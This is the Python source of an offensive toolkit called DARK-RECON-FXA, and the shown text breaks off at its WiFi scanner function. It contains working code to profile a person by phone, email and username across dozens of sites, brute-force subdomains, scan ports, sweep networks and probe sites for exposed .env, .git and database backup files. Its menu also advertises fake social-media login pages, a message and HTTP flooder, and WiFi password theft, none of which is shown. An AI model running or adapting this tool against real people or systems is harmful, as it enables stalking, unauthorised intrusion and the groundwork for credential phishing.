#!/usr/bin/env python3
# ================================================================
#   DARK-RECON-FXA
#   Stealth OSINT & Network Intelligence Tool
#   GitHub  : github.com/ashikurfxa-tech/DARK-RECON-FXA
#   Author  : AshikurFXA
#   Version : 2.0
#   Only for Educational Purpose
# ================================================================

import os
import sys
import time
import socket
import hashlib
import threading
import subprocess
import http.server
import concurrent.futures
from datetime import datetime
from urllib.parse import parse_qs
import requests
from colorama import init, Fore, Style

init(autoreset=True)

G  = Fore.GREEN
DG = Fore.LIGHTGREEN_EX
R  = Fore.RED
C  = Fore.CYAN
Y  = Fore.YELLOW
W  = Fore.WHITE
M  = Fore.MAGENTA
RS = Style.RESET_ALL
BD = Style.BRIGHT

# ─── BANNER ─────────────────────────────────────────────────────
BANNER = f"""
{M}{BD}
 ██████╗  █████╗ ██████╗ ██╗  ██╗      ██████╗ ███████╗ ██████╗ ██████╗ ███╗   ██╗      ███████╗██╗  ██╗ █████╗
 ██╔══██╗██╔══██╗██╔══██╗██║ ██╔╝      ██╔══██╗██╔════╝██╔════╝██╔═══██╗████╗  ██║      ██╔════╝╚██╗██╔╝██╔══██╗
 ██║  ██║███████║██████╔╝█████╔╝ █████╗██████╔╝█████╗  ██║     ██║   ██║██╔██╗ ██║█████╗█████╗   ╚███╔╝ ███████║
 ██║  ██║██╔══██║██╔══██╗██╔═██╗ ╚════╝██╔══██╗██╔══╝  ██║     ██║   ██║██║╚██╗██║╚════╝██╔══╝   ██╔██╗ ██╔══██║
 ██████╔╝██║  ██║██║  ██║██║  ██╗      ██║  ██║███████╗╚██████╗╚██████╔╝██║ ╚████║      ██║      ██╔╝ ██╗██║  ██║
 ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝      ╚═╝  ╚═╝╚══════╝ ╚═════╝ ╚═════╝ ╚═╝  ╚═══╝      ╚═╝      ╚═╝  ╚═╝╚═╝  ╚═╝
{RS}
  {C}{'━' * 80}{RS}
  {Y}{BD}  🌑  FXA  |  Stealth OSINT & Network Intelligence  |  v2.0  |  By AshikurFXA  🌑{RS}
  {C}{'━' * 80}{RS}
"""

DISCLAIMER = f"""
{R}{BD}
  ╔════════════════════════════════════════════════════════════════════════════╗
  ║   ⚠  LEGAL DISCLAIMER — READ BEFORE USE  ⚠                                ║
  ║                                                                            ║
  ║   DARK-RECON-FXA is created ONLY for Educational Purpose.                 ║
  ║   Unauthorized use against any target is ILLEGAL.                          ║
  ║   Developer holds NO responsibility for any misuse.                        ║
  ║   Use ONLY on systems you own or have written permission for.               ║
  ║   GitHub : ashikurfxa-tech/DARK-RECON-FXA                                 ║
  ╚════════════════════════════════════════════════════════════════════════════╝
{RS}"""

MENU = f"""
  {M}{BD}╔════════════════════════════════════════════════════════════════════════════╗{RS}
  {M}{BD}║{RS}   {Y}{BD}DARK-RECON-FXA v2.0  —  Stealth Intelligence Suite{RS}
  {M}{BD}╠════════════════════════════════════════════════════════════════════════════╣{RS}
  {M}{BD}║{RS}
  {M}{BD}║{RS}   {M}━━━━━━━━━━━━━━━━  🕵  MODULE A : OSINT  🕵  ━━━━━━━━━━━━━━━━{RS}
  {M}{BD}║{RS}   {G}[ 01 ]{RS}  {C}📱 Phone OSINT         {RS}→  Location & carrier by number
  {M}{BD}║{RS}   {G}[ 02 ]{RS}  {C}📧 Email OSINT         {RS}→  Full email intelligence
  {M}{BD}║{RS}   {G}[ 03 ]{RS}  {C}👤 Username Hunt       {RS}→  30+ platform search
  {M}{BD}║{RS}   {G}[ 04 ]{RS}  {C}🔎 IP Intelligence     {RS}→  Geolocation, ISP, ASN
  {M}{BD}║{RS}   {G}[ 05 ]{RS}  {C}🌍 Domain Recon        {RS}→  DNS, headers, subdomains
  {M}{BD}║{RS}
  {M}{BD}║{RS}   {M}━━━━━━━━━━━━━━  🌐  MODULE B : NETWORK  🌐  ━━━━━━━━━━━━━━━{RS}
  {M}{BD}║{RS}   {G}[ 06 ]{RS}  {C}🔌 Port Scanner        {RS}→  TCP scan with service detect
  {M}{BD}║{RS}   {G}[ 07 ]{RS}  {C}📡 Network Scanner     {RS}→  Live host discovery
  {M}{BD}║{RS}   {G}[ 08 ]{RS}  {C}🛡  Vulnerability Check {RS}→  Common exposure scan
  {M}{BD}║{RS}   {G}[ 09 ]{RS}  {C}🌐 Web Recon           {RS}→  Tech stack & header analysis
  {M}{BD}║{RS}   {G}[ 10 ]{RS}  {C}📶 WiFi Scanner        {RS}→  Nearby network discovery
  {M}{BD}║{RS}
  {M}{BD}║{RS}   {M}━━━━━━━━━━━━━━━  🎭  MODULE C : PHISHING  🎭  ━━━━━━━━━━━━━{RS}
  {M}{BD}║{RS}   {G}[ 11 ]{RS}  {C}📘 Facebook Page       {RS}→  Fake FB login (edu demo)
  {M}{BD}║{RS}   {G}[ 12 ]{RS}  {C}📸 Instagram Page      {RS}→  Fake IG login (edu demo)
  {M}{BD}║{RS}   {G}[ 13 ]{RS}  {C}🎵 TikTok Page         {RS}→  Fake TT login (edu demo)
  {M}{BD}║{RS}   {G}[ 14 ]{RS}  {C}💬 WhatsApp Page       {RS}→  Fake WA login (edu demo)
  {M}{BD}║{RS}   {G}[ 15 ]{RS}  {C}✈  Telegram Page       {RS}→  Fake TG login (edu demo)
  {M}{BD}║{RS}   {G}[ 16 ]{RS}  {C}📲 IMO Page            {RS}→  Fake IMO login (edu demo)
  {M}{BD}║{RS}
  {M}{BD}║{RS}   {M}━━━━━━━━━━━━━━━  💣  MODULE D : TOOLS  💣  ━━━━━━━━━━━━━━━{RS}
  {M}{BD}║{RS}   {G}[ 17 ]{RS}  {C}💣 Message Bomber      {RS}→  Email & HTTP flood test
  {M}{BD}║{RS}   {G}[ 18 ]{RS}  {C}🔑 WiFi Password       {RS}→  Saved network passwords
  {M}{BD}║{RS}   {G}[ 19 ]{RS}  {C}📡 WiFi Jammer (Edu)   {RS}→  Deauth awareness & theory
  {M}{BD}║{RS}   {G}[ 20 ]{RS}  {C}📧 Email Info          {RS}→  Deep email intelligence
  {M}{BD}║{RS}
  {M}{BD}║{RS}   {M}━━━━━━━━━━━━━━━━━  ⚡  EXTRAS  ⚡  ━━━━━━━━━━━━━━━━━━━━━━{RS}
  {M}{BD}║{RS}   {G}[ 21 ]{RS}  {C}📋 Full Target Report  {RS}→  All-in-one intelligence
  {M}{BD}║{RS}   {G}[ 22 ]{RS}  {C}ℹ  About               {RS}→  Tool information
  {M}{BD}║{RS}   {G}[ 00 ]{RS}  {R}❌ Exit               {RS}→  Quit
  {M}{BD}║{RS}
  {M}{BD}╚════════════════════════════════════════════════════════════════════════════╝{RS}
"""

# ─── HELPERS ────────────────────────────────────────────────────

def clear():
    os.system("clear" if os.name != "nt" else "cls")

def div():
    print(f"  {M}{'━' * 72}{RS}")

def pline(label, value, color=W):
    print(f"  {G}[+]{RS}  {C}{label:<26}{RS}: {color}{BD}{value}{RS}")

def good(m): print(f"  {G}[✓]{RS} {m}")
def bad(m):  print(f"  {R}[✗]{RS} {m}")
def info(m): print(f"  {C}[*]{RS} {m}")
def warn(m): print(f"  {Y}[!]{RS} {m}")

def ask(msg):
    return input(f"\n  {M}[DARK-RECON]{RS} {Y}{msg}{RS}: ").strip()

def pause():
    input(f"\n  {Y}[ Press Enter → Main Menu ]{RS}")

def loading(msg):
    print(f"\n  {C}[*]{RS} {msg}", end="", flush=True)
    for _ in range(5):
        time.sleep(0.2)
        print(f"{M}.{RS}", end="", flush=True)
    print(f" {G}{BD}Done{RS}\n")

def header(title, color=M):
    clear()
    print(BANNER)
    div()
    print(f"  {color}{BD}  🌑  {title}{RS}")
    div()
    print()

def save_result(filename, content):
    with open(filename, "w", encoding="utf-8") as f:
        f.write(content)
    good(f"Saved → {W}{filename}{RS}")

def resolve_host(host):
    try:
        return socket.gethostbyname(host)
    except socket.gaierror:
        return ""

def get_own_ip():
    try:
        return requests.get("https://api.ipify.org", timeout=5).text.strip()
    except Exception:
        return "Could not fetch"

COUNTRY_CODES = {
    "+880":"Bangladesh", "+91":"India", "+1":"USA/Canada",
    "+44":"UK", "+86":"China", "+81":"Japan", "+49":"Germany",
    "+33":"France", "+7":"Russia", "+55":"Brazil", "+61":"Australia",
    "+82":"South Korea", "+971":"UAE", "+966":"Saudi Arabia",
    "+92":"Pakistan", "+20":"Egypt", "+234":"Nigeria",
    "+27":"South Africa", "+62":"Indonesia", "+60":"Malaysia",
    "+65":"Singapore", "+66":"Thailand", "+90":"Turkey",
    "+98":"Iran", "+974":"Qatar", "+965":"Kuwait",
    "+351":"Portugal", "+34":"Spain", "+39":"Italy",
    "+31":"Netherlands", "+46":"Sweden", "+47":"Norway",
    "+48":"Poland", "+380":"Ukraine", "+30":"Greece",
}

def detect_country(number):
    for code in sorted(COUNTRY_CODES.keys(), key=lambda x: -len(x)):
        if number.startswith(code):
            return COUNTRY_CODES[code]
    return "Unknown"

def check_platform(session, platform, url):
    try:
        r = session.get(url, timeout=6, allow_redirects=True)
        return (platform, url, r.status_code == 200)
    except Exception:
        return (platform, url, False)

PLATFORMS_EMAIL = [
    ("GitHub",    "https://github.com/{}"),
    ("Gravatar",  "https://en.gravatar.com/{}"),
    ("Medium",    "https://medium.com/@{}"),
    ("WordPress", "https://{}.wordpress.com"),
    ("Blogger",   "https://{}.blogspot.com"),
    ("Tumblr",    "https://{}.tumblr.com"),
    ("Pinterest", "https://www.pinterest.com/{}"),
    ("Disqus",    "https://disqus.com/by/{}/"),
    ("Reddit",    "https://www.reddit.com/user/{}"),
    ("Patreon",   "https://www.patreon.com/{}"),
    ("Flickr",    "https://www.flickr.com/people/{}"),
    ("Spotify",   "https://open.spotify.com/user/{}"),
    ("Steam",     "https://steamcommunity.com/id/{}"),
    ("Duolingo",  "https://www.duolingo.com/profile/{}"),
    ("Last.fm",   "https://www.last.fm/user/{}"),
    ("Keybase",   "https://keybase.io/{}"),
    ("Dev.to",    "https://dev.to/{}"),
    ("Replit",    "https://replit.com/@{}"),
]

PLATFORMS_USER = [
    ("GitHub",     "https://github.com/{}"),
    ("Twitter/X",  "https://twitter.com/{}"),
    ("Instagram",  "https://www.instagram.com/{}"),
    ("Reddit",     "https://www.reddit.com/user/{}"),
    ("TikTok",     "https://www.tiktok.com/@{}"),
    ("Pinterest",  "https://www.pinterest.com/{}"),
    ("Tumblr",     "https://{}.tumblr.com"),
    ("Twitch",     "https://www.twitch.tv/{}"),
    ("YouTube",    "https://www.youtube.com/@{}"),
    ("Medium",     "https://medium.com/@{}"),
    ("Dev.to",     "https://dev.to/{}"),
    ("GitLab",     "https://gitlab.com/{}"),
    ("Keybase",    "https://keybase.io/{}"),
    ("Replit",     "https://replit.com/@{}"),
    ("Pastebin",   "https://pastebin.com/u/{}"),
    ("Steam",      "https://steamcommunity.com/id/{}"),
    ("Spotify",    "https://open.spotify.com/user/{}"),
    ("Last.fm",    "https://www.last.fm/user/{}"),
    ("Duolingo",   "https://www.duolingo.com/profile/{}"),
    ("Flickr",     "https://www.flickr.com/people/{}"),
    ("Quora",      "https://www.quora.com/profile/{}"),
    ("HackerNews", "https://news.ycombinator.com/user?id={}"),
    ("Gravatar",   "https://en.gravatar.com/{}"),
    ("WordPress",  "https://{}.wordpress.com"),
    ("Blogger",    "https://{}.blogspot.com"),
    ("Disqus",     "https://disqus.com/by/{}/"),
    ("Patreon",    "https://www.patreon.com/{}"),
    ("Snapchat",   "https://www.snapchat.com/add/{}"),
    ("VK",         "https://vk.com/{}"),
    ("Telegram",   "https://t.me/{}"),
]

SUBDOMAINS = [
    "www","mail","ftp","admin","api","app","blog","cdn","chat","cpanel",
    "dashboard","dev","docs","email","forum","git","help","imap","login",
    "m","mobile","mx","ns1","ns2","old","pop","portal","remote","secure",
    "shop","smtp","ssh","staging","static","support","test","upload","vpn",
    "web","webmail","wiki","beta","alpha","demo","cloud","db","files",
    "images","img","media","store","search","status","assets","backup",
    "config","data","internal","labs","legacy","sandbox","server","services",
    "monitor","analytics","auth","cdn2","download","api2","mobile2","en",
]

COMMON_PORTS = {
    21:"FTP", 22:"SSH", 23:"Telnet", 25:"SMTP", 53:"DNS",
    80:"HTTP", 110:"POP3", 143:"IMAP", 443:"HTTPS", 445:"SMB",
    3306:"MySQL", 3389:"RDP", 5432:"PostgreSQL", 6379:"Redis",
    8080:"HTTP-Alt", 8443:"HTTPS-Alt", 27017:"MongoDB",
    1433:"MSSQL", 9200:"Elasticsearch", 5900:"VNC",
    2181:"Zookeeper", 11211:"Memcached", 1521:"Oracle",
    873:"Rsync", 5000:"Flask/Dev", 8888:"Jupyter",
}

VULN_PATHS = [
    ("/admin","Admin panel"),("/administrator","Admin panel"),
    ("/wp-admin","WordPress admin"),("/wp-login.php","WordPress login"),
    ("/phpmyadmin","phpMyAdmin"),("/phpinfo.php","PHP info page"),
    ("/.env",".env file"),("/.git/config","Git config"),
    ("/.git/HEAD","Git HEAD"),("/config.php","Config PHP"),
    ("/config.yml","Config YAML"),("/config.json","Config JSON"),
    ("/backup.zip","Backup archive"),("/backup.sql","DB backup"),
    ("/db.sql","Database file"),("/debug","Debug endpoint"),
    ("/server-status","Apache status"),("/robots.txt","Robots.txt"),
    ("/sitemap.xml","Sitemap"),("/xmlrpc.php","WordPress XMLRPC"),
    ("/readme.html","CMS readme"),("/api/v1","API v1"),
    ("/api/v2","API v2"),("/swagger","Swagger docs"),
    ("/actuator","Spring actuator"),("/console","Console"),
    ("/test","Test page"),("/old","Old directory"),
    ("/crossdomain.xml","Cross-domain policy"),("/license.txt","License file"),
]

# ================================================================
# MODULE A — OSINT
# ================================================================

def phone_osint():
    header("PHONE OSINT — Location & Carrier Intel")
    number = ask("Phone number with country code  (e.g. +8801XXXXXXXXX)")
    if not number or len(number) < 7:
        bad("Invalid number."); pause(); return
    loading("Analyzing phone number")
    result = {}
    try:
        r = requests.get(
            f"https://phonevalidation.abstractapi.com/v1/?api_key=free&phone={number}",
            timeout=8
        )
        data = r.json()
        if data.get("valid"):
            result = {
                "Number":       data.get("phone", number),
                "Country":      data.get("country",{}).get("name","N/A"),
                "Country Code": data.get("country",{}).get("code","N/A"),
                "Location":     data.get("location","N/A"),
                "Carrier":      data.get("carrier","N/A"),
                "Line Type":    data.get("type","N/A"),
                "Valid":        "Yes",
            }
    except Exception:
        pass
    digits = "".join(filter(str.isdigit, number))
    result.update({
        "Number (Input)":   number,
        "Detected Country": detect_country(number),
        "Total Digits":     str(len(digits)),
        "Format":           "E.164 International" if number.startswith("+") else "Local",
        "Analyzed At":      datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "Tool":             "DARK-RECON-FXA v2.0",
    })
    div()
    for k, v in result.items():
        pline(k, v, G if v not in ("N/A","Unknown","") else Y)
    div()
    out = f"DARK-RECON-FXA — Phone OSINT\n{'='*52}\n"
    for k, v in result.items():
        out += f"{k:<26}: {v}\n"
    if ask("Save result? (y/n)").lower() == "y":
        save_result(f"phone_{digits}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", out)
    pause()


def email_osint():
    header("EMAIL OSINT — Full Intelligence by Email")
    email = ask("Email address  (e.g. target@gmail.com)")
    if "@" not in email:
        bad("Invalid email."); pause(); return
    username = email.split("@")[0]
    domain   = email.split("@")[1]
    loading("Gathering email intelligence")
    result = {
        "Email Address": email,
        "Username":      username,
        "Domain":        domain,
        "Profile URL":   f"https://profiles.google.com/{username}",
        "YouTube":       f"https://www.youtube.com/@{username}",
        "Blogger":       f"https://{username}.blogspot.com",
        "Gravatar":      f"https://en.gravatar.com/{username}",
    }
    try:
        r = requests.get(
            f"https://dns.google/resolve?name={domain}&type=MX", timeout=6
        )
        mx = [a.get("data","") for a in r.json().get("Answer",[])]
        result["MX Records"] = ", ".join(mx[:2]) if mx else "Not found"
    except Exception:
        result["MX Records"] = "Could not fetch"
    div()
    for k, v in result.items():
        pline(k, v, C)
    div()
    info(f"Checking {len(PLATFORMS_EMAIL)} platforms...")
    found  = []
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0"})
    with concurrent.futures.ThreadPoolExecutor(max_workers=20) as executor:
        futures = {
            executor.submit(check_platform, session, p, u.format(username)): p
            for p, u in PLATFORMS_EMAIL
        }
        for future in concurrent.futures.as_completed(futures):
            p, u, exists = future.result()
            if exists:
                print(f"  {G}[FOUND]{RS}  {C}{p:<18}{RS}  {W}{u}{RS}")
                found.append((p, u))
            else:
                print(f"  {R}[ -- ]{RS}  {Y}{p}{RS}")
    div()
    good(f"{G}{len(found)}{RS} platform(s) found")
    out = f"DARK-RECON-FXA — Email OSINT\n{'='*52}\nEmail: {email}\n\n"
    for k, v in result.items():
        out += f"{k:<26}: {v}\n"
    out += "\n[PLATFORMS]\n"
    for p, u in found:
        out += f"  {p:<18}: {u}\n"
    if ask("Save result? (y/n)").lower() == "y":
        save_result(f"email_{username}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", out)
    pause()


def username_hunt():
    header("USERNAME HUNT — 30+ Platform Search")
    username = ask("Username to search")
    if not username:
        bad("No username entered."); pause(); return
    info(f"Scanning {len(PLATFORMS_USER)} platforms for '{W}{username}{RS}'...")
    div()
    found   = []
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0"})
    with concurrent.futures.ThreadPoolExecutor(max_workers=30) as executor:
        futures = {
            executor.submit(check_platform, session, p, u.format(username)): p
            for p, u in PLATFORMS_USER
        }
        for future in concurrent.futures.as_completed(futures):
            p, u, exists = future.result()
            if exists:
                print(f"  {G}[FOUND]{RS}  {C}{p:<18}{RS}  {W}{u}{RS}")
                found.append((p, u))
            else:
                print(f"  {R}[ -- ]{RS}  {Y}{p}{RS}")
    div()
    good(f"{G}{len(found)}{RS} profile(s) found out of {len(PLATFORMS_USER)}")
    if found and ask("Save result? (y/n)").lower() == "y":
        out = f"DARK-RECON-FXA — Username Hunt\nUsername: {username}\nDate: {datetime.now()}\n\n"
        for p, u in found:
            out += f"{p:<18}: {u}\n"
        save_result(f"username_{username}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", out)
    pause()


def ip_intelligence():
    header("IP INTELLIGENCE — Geolocation & ISP")
    ip_input = ask("IP address  (press Enter for your own IP)")
    if not ip_input:
        ip_input = get_own_ip()
        info(f"Your public IP: {W}{ip_input}{RS}")
    loading(f"Tracking {ip_input}")
    try:
        r = requests.get(f"https://ipapi.co/{ip_input}/json/", timeout=8)
        data = r.json()
        if "error" in data:
            bad(f"API error: {data.get('reason','unknown')}"); pause(); return
        result = {
            "IP Address":    data.get("ip",           "N/A"),
            "Hostname":      data.get("hostname",      "N/A"),
            "City":          data.get("city",          "N/A"),
            "Region":        data.get("region",        "N/A"),
            "Country":       data.get("country_name",  "N/A"),
            "Country Code":  data.get("country_code",  "N/A"),
            "Continent":     data.get("continent_code","N/A"),
            "Postal Code":   data.get("postal",        "N/A"),
            "Latitude":      str(data.get("latitude",  "N/A")),
            "Longitude":     str(data.get("longitude", "N/A")),
            "Timezone":      data.get("timezone",      "N/A"),
            "UTC Offset":    data.get("utc_offset",    "N/A"),
            "ISP / Org":     data.get("org",           "N/A"),
            "ASN":           str(data.get("asn",       "N/A")),
            "Currency":      data.get("currency_name", "N/A"),
            "Calling Code":  data.get("country_calling_code","N/A"),
            "Languages":     data.get("languages",     "N/A"),
            "Google Maps":   f"https://maps.google.com/?q={data.get('latitude')},{data.get('longitude')}",
            "Analyzed At":   datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        div()
        for k, v in result.items():
            pline(k, v, G if v not in ("N/A","") else Y)
        div()
        out = f"DARK-RECON-FXA — IP Intelligence\n{'='*52}\nDate: {datetime.now()}\n\n"
        for k, v in result.items():
            out += f"{k:<26}: {v}\n"
        if ask("Save result? (y/n)").lower() == "y":
            save_result(f"ip_{ip_input.replace('.','_')}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", out)
    except Exception as ex:
        bad(f"Error: {ex}")
    pause()


def domain_recon():
    header("DOMAIN RECON — Full Reconnaissance")
    domain = ask("Domain  (e.g. example.com)")
    domain = domain.replace("http://","").replace("https://","").strip("/")
    if not domain or "." not in domain:
        bad("Invalid domain."); pause(); return
    ip  = resolve_host(domain)
    out = f"DARK-RECON-FXA — Domain Recon\n{'='*52}\nDomain: {domain}\nDate: {datetime.now()}\n\n"
    div()
    pline("Domain", domain, W)
    pline("IP",     ip if ip else "Could not resolve", G if ip else R)
    info("Fetching HTTP headers...")
    try:
        r = requests.get(f"https://{domain}", timeout=8, headers={"User-Agent":"Mozilla/5.0"})
        for h in ["Server","X-Powered-By","Content-Type","X-Frame-Options",
                  "Strict-Transport-Security","X-Content-Type-Options","CF-Ray"]:
            val = r.headers.get(h,"Not present")
            pline(f"Header: {h}", val, C if val != "Not present" else Y)
            out += f"Header {h:<28}: {val}\n"
    except Exception as ex:
        warn(f"Header fetch failed: {ex}")
    div()
    info("Fetching DNS records...")
    for rtype in ["A","AAAA","MX","NS","TXT","CNAME","SOA"]:
        try:
            r = requests.get(
                f"https://dns.google/resolve?name={domain}&type={rtype}", timeout=5
            )
            for a in r.json().get("Answer",[])[:2]:
                val = a.get("data","")
                pline(f"DNS {rtype}", val, DG)
                out += f"DNS {rtype:<26}: {val}\n"
        except Exception:
            pass
    div()
    info(f"Scanning {len(SUBDOMAINS)} subdomains...")
    found_subs = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=60) as executor:
        futures = [
            executor.submit(lambda s: (f"{s}.{domain}", resolve_host(f"{s}.{domain}")), sub)
            for sub in SUBDOMAINS
        ]
        for f in concurrent.futures.as_completed(futures):
            full, fip = f.result()
            if fip:
                print(f"  {G}[SUB]{RS}  {C}{full:<42}{RS}  {W}{fip}{RS}")
                found_subs.append((full, fip))
                out += f"Subdomain: {full:<38} -> {fip}\n"
    div()
    good(f"{len(found_subs)} subdomain(s) found")
    if ask("Save result? (y/n)").lower() == "y":
        save_result(f"domain_{domain.replace('.','_')}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", out)
    pause()

# ================================================================
# MODULE B — NETWORK
# ================================================================

def scan_port(host, port, timeout):
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(timeout)
            return (port, s.connect_ex((host, port)) == 0)
    except Exception:
        return (port, False)


def port_scanner():
    header("PORT SCANNER — TCP Detection")
    target = ask("Target IP or domain")
    if not target:
        bad("No target."); pause(); return
    ip = resolve_host(target)
    if not ip:
        bad(f"Could not resolve: {target}"); pause(); return
    print(f"""
  {G}[1]{RS} Common Ports (25 — fast)
  {G}[2]{RS} Custom Range
  {G}[3]{RS} Top 1000 Ports
  {G}[4]{RS} Full 1-65535 (slow)
    """)
    choice = ask("Select scan type")
    if choice == "1":
        ports = list(COMMON_PORTS.keys()); timeout = 0.5
    elif choice == "2":
        try:
            start = int(ask("Start port"))
            end   = int(ask("End port"))
            ports = list(range(start, end + 1)); timeout = 0.5
        except ValueError:
            bad("Invalid range."); pause(); return
    elif choice == "3":
        ports = list(range(1, 1001)); timeout = 0.4
    elif choice == "4":
        ports = list(range(1, 65536)); timeout = 0.3
        warn("Full scan takes time.")
    else:
        bad("Invalid choice."); pause(); return
    div()
    pline("Target",  target, W)
    pline("IP",      ip, G)
    pline("Ports",   str(len(ports)), Y)
    pline("Started", datetime.now().strftime("%H:%M:%S"), C)
    div()
    open_ports = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=200) as executor:
        futures = {executor.submit(scan_port, ip, p, timeout): p for p in ports}
        done = 0
        for future in concurrent.futures.as_completed(futures):
            port, is_open = future.result()
            done += 1
            if is_open:
                service = COMMON_PORTS.get(port,"Unknown")
                print(f"  {G}[OPEN]{RS}  Port {C}{port:<6}{RS}  {Y}{service}{RS}")
                open_ports.append((port, service))
            if done % 1000 == 0:
                info(f"Progress: {done}/{len(ports)}")
    div()
    good(f"{G}{len(open_ports)}{RS} open port(s) found")
    if open_ports and ask("Save result? (y/n)").lower() == "y":
        out = f"DARK-RECON-FXA — Port Scan\nTarget: {target} ({ip})\nDate: {datetime.now()}\n\n"
        for p, s in sorted(open_ports):
            out += f"[OPEN] {p:<6} {s}\n"
        save_result(f"portscan_{target.replace('.','_')}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", out)
    pause()


def network_scanner():
    header("NETWORK SCANNER — Live Host Discovery")
    warn("Use ONLY on your own network!")
    base  = ask("Network base  (e.g. 192.168.1)")
    start = int(ask("Start host  (e.g. 1)") or "1")
    end   = int(ask("End host    (e.g. 254)") or "254")
    targets = [f"{base}.{i}" for i in range(start, end + 1)]
    info(f"Sweeping {len(targets)} hosts...")
    div()
    alive = []

    def ping_host(ip):
        try:
            result = subprocess.run(
                ["ping","-c","1","-W","1",ip],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
            )
            return (ip, result.returncode == 0)
        except Exception:
            return (ip, False)

    with concurrent.futures.ThreadPoolExecutor(max_workers=60) as executor:
        futures = {executor.submit(ping_host, ip): ip for ip in targets}
        for future in concurrent.futures.as_completed(futures):
            ip, is_alive = future.result()
            if is_alive:
                hostname = ""
                try:
                    hostname = socket.gethostbyaddr(ip)[0]
                except Exception:
                    pass
                print(f"  {G}[ALIVE]{RS}  {W}{ip:<18}{RS}  {C}{hostname}{RS}")
                alive.append((ip, hostname))
    div()
    good(f"{G}{len(alive)}{RS} live host(s) found")
    if alive and ask("Save result? (y/n)").lower() == "y":
        out = f"DARK-RECON-FXA — Network Scan\nRange: {base}.{start}-{end}\nDate: {datetime.now()}\n\n"
        for ip, hn in alive:
            out += f"{ip:<18} {hn}\n"
        save_result(f"netscan_{base.replace('.','_')}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", out)
    pause()


def vuln_check():
    header("VULNERABILITY CHECK — Exposure Scan")
    target = ask("Target URL  (e.g. https://example.com)")
    target = target.rstrip("/")
    if not target.startswith("http"):
        target = "https://" + target
    warn(f"Scanning: {W}{target}{RS}")
    info(f"Checking {len(VULN_PATHS)} paths...")
    div()
    found   = []
    session = requests.Session()
    session.headers.update({"User-Agent":"Mozilla/5.0"})
    out = f"DARK-RECON-FXA — Vulnerability Check\nTarget: {target}\nDate: {datetime.now()}\n\n"

    def check_path(path, label):
        url = target + path
        try:
            r = session.get(url, timeout=5, allow_redirects=True)
            if r.status_code in (200,301,302,403):
                return (path, label, r.status_code, url)
        except Exception:
            pass
        return (path, label, 0, url)

    with concurrent.futures.ThreadPoolExecutor(max_workers=20) as executor:
        futures = [executor.submit(check_path, p, l) for p, l in VULN_PATHS]
        for future in concurrent.futures.as_completed(futures):
            path, label, code, url = future.result()
            if code == 200:
                print(f"  {R}[VULN]{RS}  {Y}{label:<36}{RS}  {G}{code}{RS}  {W}{url}{RS}")
                found.append((label, code, url))
                out += f"[VULN] {label:<36} {code}  {url}\n"
            elif code in (301,302):
                print(f"  {Y}[REDIR]{RS}  {C}{label:<36}{RS}  {Y}{code}{RS}")
            elif code == 403:
                print(f"  {C}[DENY]{RS}   {C}{label:<36}{RS}  {Y}{code}{RS}")
    div()
    if found:
        warn(f"{R}{len(found)}{RS} potential exposure(s) found!")
    else:
        good("No obvious exposures found.")
    if found and ask("Save result? (y/n)").lower() == "y":
        save_result(f"vuln_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", out)
    pause()


def web_recon():
    header("WEB RECON — Tech Stack Analysis")
    target = ask("Target URL  (e.g. https://example.com)")
    if not target.startswith("http"):
        target = "https://" + target
    loading(f"Analyzing {target}")
    try:
        r = requests.get(target, timeout=10, headers={"User-Agent":"Mozilla/5.0"})
        div()
        pline("URL",           target, W)
        pline("Status Code",   str(r.status_code), G if r.status_code==200 else R)
        pline("Response Time", f"{r.elapsed.total_seconds():.2f}s", C)
        pline("Content-Length",str(len(r.content))+" bytes", Y)
        div()
        h    = r.headers
        body = r.text.lower()
        tech = []
        if "nginx"      in h.get("Server","").lower():  tech.append("Nginx")
        if "apache"     in h.get("Server","").lower():  tech.append("Apache")
        if "cloudflare" in h.get("Server","").lower():  tech.append("Cloudflare")
        if "x-powered-by" in h:                         tech.append(f"Powered-By: {h['X-Powered-By']}")
        if "wp-content" in body:                        tech.append("WordPress")
        if "joomla"     in body:                        tech.append("Joomla")
        if "drupal"     in body:                        tech.append("Drupal")
        if "shopify"    in body:                        tech.append("Shopify")
        if "react"      in body:                        tech.append("React")
        if "angular"    in body:                        tech.append("Angular")
        if "vue"        in body:                        tech.append("Vue.js")
        if "jquery"     in body:                        tech.append("jQuery")
        if "bootstrap"  in body:                        tech.append("Bootstrap")
        if "laravel"    in body:                        tech.append("Laravel")
        if "django"     in body:                        tech.append("Django")
        if "cf-ray" in {k.lower() for k in h.keys()}:  tech.append("Cloudflare CDN")
        info("Technology Detection:")
        for t in tech:
            print(f"  {G}[TECH]{RS}  {C}{t}{RS}")
        if not tech:
            info("No common tech detected")
        div()
        info("Security Headers:")
        security_headers = [
            "Strict-Transport-Security","X-Frame-Options",
            "X-Content-Type-Options","Content-Security-Policy",
            "X-XSS-Protection","Referrer-Policy","Permissions-Policy",
        ]
        out = f"DARK-RECON-FXA — Web Recon\nTarget: {target}\nDate: {datetime.now()}\n\n"
        out += f"Status: {r.status_code}\nTech: {', '.join(tech)}\n\n"
        for sh in security_headers:
            val = h.get(sh)
            if val:
                print(f"  {G}[OK]{RS}      {C}{sh:<36}{RS}  {W}{val[:45]}{RS}")
            else:
                print(f"  {Y}[MISSING]{RS}  {Y}{sh}{RS}")
            out += f"{sh}: {h.get(sh,'MISSING')}\n"
        div()
        if ask("Save result? (y/n)").lower() == "y":
            save_result(f"webrecon_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", out)
    except Exception as ex:
        bad(f"Error: {ex}")
    pause()


def wifi_scanner():
    header("WIFI SCANNER — Nearby Network Discovery")
